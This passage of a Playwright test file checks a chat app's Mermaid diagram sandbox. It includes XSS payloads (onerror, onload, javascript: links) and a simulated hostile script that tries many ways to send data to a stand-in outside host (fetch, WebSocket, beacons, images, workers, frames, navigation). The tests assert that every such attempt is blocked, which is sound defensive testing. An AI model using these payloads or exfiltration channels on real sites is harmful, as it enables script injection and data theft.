    await expect(scope.page().getByTestId("mermaid-zoom")).toHaveCount(0);
  };

  await page.goto(`/c/${conv.id}`);
  const reply = lastAssistant(page);
  await fits(reply, reply, true, "answer");

  const share = await page.request.post(`/api/conversations/${conv.id}/shares`, {
    data: { target: { audience: "users", userIds: [viewer.id] }, mode: "live" },
    headers: csrf(baseURL!),
  });
  expect(share.status()).toBe(201);
  const { id } = (await share.json()) as { id: string };
  const vctx = await browser.newContext(phone);
  const vpage = await vctx.newPage();
  await signIn(vpage, baseURL!, viewer);
  await vpage.goto(`/shared/${id}`);
  const view = vpage.getByTestId("shared-view");
  const item = view.getByTestId("shared-message").last();
  await fits(item, item, false, "share");
  await within(item, view, "share: message");
  // Nothing sticks out sideways.
  expect(await vpage.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(390);
  await octx.close();
  await vctx.close();
});

test("a public link's original keeps a diagram as its code (no picture there)", async ({ page, baseURL }) => {
  await useAccount(page, MOM);
  const tag = crypto.randomUUID().slice(0, 8);
  const conv = await newConversation(page.request, baseURL!, `공개 도식 ${tag}`);
  await runAndWait(
    page.request,
    baseURL!,
    conv.id,
    `/artifact markdown 공개 도식 ${tag}\n# 도식 ${tag}\n\n${fence('flowchart LR\n  A["공개 시작"] --> B["끝"]')}`,
  );
  const list = (await (await page.request.get(`/api/conversations/${conv.id}/artifacts`)).json()) as {
    items: { id: string }[];
  };
  const made = await page.request.post(`/api/artifacts/${list.items[0]!.id}/public-links`, {
    data: { version: 1, expiresInDays: 7 },
    headers: csrf(baseURL!),
  });
  expect(made.status()).toBe(201);
  const { path } = (await made.json()) as { path: string };
  const raw = await page.request.get(`${path}/raw`);
  expect(raw.status()).toBe(200);
  const html = await raw.text();
  expect(html).toContain("flowchart LR");
  expect(html).toContain("공개 시작");
  expect(html).toMatch(/<pre[^>]*>\s*<code[^>]*mermaid/);
  expect(html).not.toMatch(/<svg|<img/i);
});

test("an answer with a cited paragraph, a [1] inside a diagram's source and an uncited wide table still behaves", async ({
  page,
  baseURL,
  isMobile,
}) => {
  await useAccount(page, MOM);
  const problems = watchPage(page);
  const conv = await newConversation(
    page.request,
    baseURL!,
    `출처와 도식 ${crypto.randomUUID().slice(0, 6)}`,
  );
  await page.goto(`/c/${conv.id}`);
  await send(page, "/cite diagram");
  const reply = lastAssistant(page);
  await expect(reply).toHaveAttribute("data-status", "complete", { timeout: 15_000 });
  // One citation: the paragraph's. The [1] in the diagram's source is code, not a chip.
  await expect(reply.getByTestId("citation-marker")).toHaveText(["1"]);
  await expect(reply.getByTestId("citation-chip")).toHaveCount(1);
  const block = reply.getByTestId("mermaid");
  await expect(block).toHaveAttribute("data-state", "diagram", { timeout: 15_000 });
  await expect(block.getByTestId("citation-marker")).toHaveCount(0);
  // Its source as written: in the source view and in the copy.
  await block.getByTestId("mermaid-toggle").click();
  await expect(block.locator("pre")).toContainText('A["메모리 가격 회복 [1]"]');
  await page.context().grantPermissions(["clipboard-read", "clipboard-write"]);
  await block.getByRole("button", { name: "코드 복사" }).click();
  expect(await page.evaluate(() => navigator.clipboard.readText())).toContain('A["메모리 가격 회복 [1]"]');
  await block.getByTestId("mermaid-toggle").click();
  await expect(block).toHaveAttribute("data-state", "diagram");
  // The wide table: in its own sideways scroller, never wider than the answer.
  const wrap = reply.locator(".tablewrap");
  await expect(wrap).toHaveCount(1);
  expect(await wrap.evaluate((el) => getComputedStyle(el).overflowX)).toMatch(/auto|scroll/);
  await within(wrap, reply, "table");
  // The uncited claim is marked; the summary line moves to each mark in turn.
  const marks = reply.getByTestId("citation-missing");
  await expect(marks.filter({ hasText: "미국 수출 비중이 가장 컸어요." })).toHaveCount(1);
  const jump = reply.getByTestId("citation-missing-warning");
  await expect(jump).toHaveJSProperty("tagName", "BUTTON");
  const n = await marks.count();
  // #391: the summary line opens the marks at the first one; "다음 ↓" moves on, round again after the last.
  for (let i = 0; i <= n; i++) {
    const press = i === 0 ? jump : reply.getByTestId("citation-missing-next");
    if (isMobile) await press.tap();
    else await press.click();
    await expect(marks.nth(i % n)).toBeFocused();
  }
  expect(problems).toEqual([]);
});

test("mermaid never touches the app's document: drawing happens in the sandboxed frame, only one img comes back", async ({
  page,
  baseURL,
}) => {
  await useAccount(page, MOM);
  const problems = watchPage(page, { inertHandlers: true });
  const tag = crypto.randomUUID().slice(0, 8);
  const conv = await newConversation(page.request, baseURL!, `격리 ${tag}`);
  await page.goto(`/c/${conv.id}`);
  // Every element added to the app's document while the diagram is drawn.
  await page.evaluate(() => {
    const w = window as unknown as { __added: string[] };
    w.__added = [];
    new MutationObserver((ms) => {
      for (const m of ms)
        for (const n of m.addedNodes) {
          if (!(n instanceof Element)) continue;
          for (const e of [n, ...n.querySelectorAll("*")]) {
            const svgish = e.namespaceURI === "http://www.w3.org/2000/svg" || /^mmd-|^dmmd-/.test(e.id);
            const handler = [...e.attributes].some((a) => /^on/i.test(a.name));
            if (svgish || handler) w.__added.push(e.outerHTML.slice(0, 120));
          }
        }
    }).observe(document, { subtree: true, childList: true });
  });
  const hostile = [
    "flowchart TD",
    '  A["<img src=x onerror=window.__pwned=1>"] --> B["<svg onload=window.__pwned=2><circle/></svg>"]',
    '  B --> C["<b onmouseover=window.__pwned=3>굵게</b>"]',
    "  click A call alert()",
    '  click C "javascript:window.__pwned=4"',
  ].join("\n");
  await send(page, `/mdecho\n${fence(hostile)}`);
  const block = lastAssistant(page).getByTestId("mermaid");
  await expect(block).toHaveAttribute("data-state", "diagram", { timeout: 15_000 });
  await expect(block.locator("img")).toHaveCount(1);
  // The frame: sandboxed without same-origin (an opaque origin), its page under its own no-network CSP.
  const frame = page.locator("iframe[data-mermaid-frame]");
  await expect(frame).toHaveCount(1);
  await expect(frame).toHaveAttribute("sandbox", "allow-scripts");
  const res = await page.request.get("/mermaid-frame");
  const csp = res.headers()["content-security-policy"]!;
  expect(csp).toContain("sandbox allow-scripts");
  expect(csp).toContain("connect-src 'none'");
  expect(csp).toContain("default-src 'none'");
  // The app's own CSP is unchanged.
  const app = await page.request.get(`/c/${conv.id}`);
  expect(app.headers()["content-security-policy"]).toContain("script-src 'self';");
  expect(app.headers()["content-security-policy"]).not.toContain("sandbox");
  await page.waitForTimeout(300);
  expect(await page.evaluate(() => (window as unknown as { __added: string[] }).__added)).toEqual([]);
  expect(await page.evaluate(() => (window as { __pwned?: number }).__pwned)).toBeUndefined();
  expect(problems).toEqual([]);
});

test("blob URLs are released when the diagram goes away", async ({ page, baseURL }) => {
  await useAccount(page, MOM);
  await page.addInitScript(() => {
    const w = window as unknown as { __revoked: string[] };
    w.__revoked = [];
    const revoke = URL.revokeObjectURL.bind(URL);
    URL.revokeObjectURL = (u: string) => (w.__revoked.push(u), revoke(u));
  });
  const tag = crypto.randomUUID().slice(0, 8);
  const conv = await newConversation(page.request, baseURL!, `해제 ${tag}`);
  await page.goto(`/c/${conv.id}`);
  await send(page, `/mdecho\n${fence("flowchart LR\n  A --> B")}`);
  const img = lastAssistant(page).getByTestId("mermaid-img");
  await expect(img).toHaveAttribute("src", /^blob:/);
  const src = (await img.getAttribute("src"))!;
  // Another page of the app (no reload): the block unmounts, its URL is released.
  await page.evaluate(() => {
    history.pushState(null, "", "/settings");
    dispatchEvent(new PopStateEvent("popstate"));
  });
  await expect(page).toHaveURL(/\/settings/);
  await expect
    .poll(() => page.evaluate(() => (window as unknown as { __revoked: string[] }).__revoked))
    .toContain(src);
});

test("a contaminated diagram frame cannot reach the network: fetch, sockets, images, WebRTC, frames, navigation", async ({
  page,
}) => {
  await useAccount(page, MOM);
  // The outside address (198.51.100.0/24 is reserved for documentation) answers every request it really gets, so a
  // leak shows up as a response; a request the browser refuses fails with its CSP reason before it leaves.
  const reached: string[] = [];
  const refused = new Map<string, string>();
  await page.context().route("http://198.51.100.7/**", (route) => {
    reached.push(route.request().url());
    return route.fulfill({ status: 200, body: "ok" });
  });
  page.on("requestfailed", (r) => {
    if (r.url().includes("198.51.100.")) refused.set(r.url(), r.failure()?.errorText ?? "");
  });
  await page.goto("/settings");
  // A frame of our page as the app makes it, given a hostile bundle instead of mermaid's (as if mermaid had a hole
  // that let diagram text run as script): it tries every way out it can and reports what it got.
  const report = await page.evaluate(async () => {
    const f = document.createElement("iframe");
    f.setAttribute("sandbox", "allow-scripts");
    f.src = "/mermaid-frame";
    const code = `(async () => {
      const r = {};
      const X = "http://198.51.100.7";
      r.rtcGlobals = Object.getOwnPropertyNames(window).filter((n) => /RTC/.test(n) && window[n] !== undefined);
      r.rtc = typeof RTCPeerConnection;
      try { new window.webkitRTCPeerConnection({}); r.webkitRtc = "made"; } catch (e) { r.webkitRtc = "blocked"; }
      try { await fetch(X + "/fetch"); r.fetch = "ok"; } catch { r.fetch = "blocked"; }
      try { const x = new XMLHttpRequest(); x.open("GET", X + "/xhr"); x.send(); } catch {}
      try { new WebSocket("ws://198.51.100.7/ws"); } catch {}
      try { new EventSource(X + "/es"); } catch {}
      try { navigator.sendBeacon(X + "/beacon", "x"); } catch {}
      const img = new Image(); img.src = X + "/img.png"; document.body.append(img);
      const css = document.createElement("style"); css.textContent = "body{background:url(" + X + "/css.png)}"; document.head.append(css);
      const link = document.createElement("link"); link.rel = "prefetch"; link.href = X + "/prefetch"; document.head.append(link);
      // worker-src 'none': the worker never loads (an error event, not a throw), so its fetch never happens.
      try {
        const wk = new Worker(URL.createObjectURL(new Blob(["fetch('" + X + "/worker')"])));
        r.worker = await new Promise((z) => {
          wk.onerror = () => z("blocked");
          setTimeout(() => z("ran?"), 400);
        });
      } catch {
        r.worker = "blocked";
      }
      const child = document.createElement("iframe"); child.src = X + "/child"; document.body.append(child);
      const blank = document.createElement("iframe"); document.body.append(blank);
      try { r.blankRtc = typeof blank.contentWindow.RTCPeerConnection; } catch { r.blankRtc = "cross-origin"; }
      try { window.open(X + "/popup"); } catch {}
      try { top.location.href = X + "/top"; } catch (e) { r.top = "blocked"; }
      await new Promise((z) => setTimeout(z, 500));
      parent.postMessage({ type: "contaminated", r }, "*");
      setTimeout(() => { location.href = X + "/self?leak=1"; }, 50);
    })();`;
    return new Promise((resolve) => {
      addEventListener("message", (e) => {
        if (e.source !== f.contentWindow) return;
        const d = e.data as { type?: string; r?: unknown };
        if (d?.type === "agentlee:mermaid-boot")
          f.contentWindow!.postMessage({ type: "agentlee:mermaid-code", code }, "*");
        if (d?.type === "contaminated") resolve(d.r);
      });
      document.body.append(f);
    });
  });
  expect(report).toMatchObject({
    rtcGlobals: [],
    rtc: "undefined",
    webkitRtc: "blocked",
    fetch: "blocked",
    worker: "blocked",
    blankRtc: "cross-origin",
    top: "blocked",
  });
  // The frame's attempt to navigate itself away (refused by the app page's CSP) and everything else: no request
  // ever left for the outside address.
  await page.waitForTimeout(1500);
  expect(reached).toEqual([]);
  for (const [url, why] of refused) expect(why, url).toMatch(/BLOCKED_BY_CSP|csp/i);
  expect(page.url()).toMatch(/\/settings$/);
});
